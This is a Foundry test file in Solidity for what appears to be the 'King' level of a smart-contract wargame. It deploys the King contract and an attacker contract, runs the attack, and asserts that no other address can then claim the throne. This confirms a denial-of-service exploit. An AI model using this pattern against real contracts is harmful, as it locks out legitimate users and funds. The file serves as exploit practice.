// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level09_King.sol";
import "../../src/levels/KingAttacker.sol";

contract Level09Test is Test {
    King public king;
    KingAttacker public kingattacker;
    address attacker = makeAddr("attacker");

    function setUp() public {
        vm.deal(address(this), 10 ether); // give test contract ETH
        king = new King{value: 2 ether}();
        kingattacker = new KingAttacker();
        vm.deal(address(kingattacker), 5 ether);
    }

    function test_Exploit() public {
        kingattacker.attack{value: 3 ether}(address(king));
        console.log(address(kingattacker));
        console.log(king._king());
        console.log(king.prize());

        //try to become king using another address
        vm.startPrank(attacker);
        vm.deal(attacker, 8 ether);
        (bool success,) = payable(king).call{value: 4 ether}("");
        vm.stopPrank();
        assertEq(success, false, "test failed");
    }
    receive() external payable {}
}
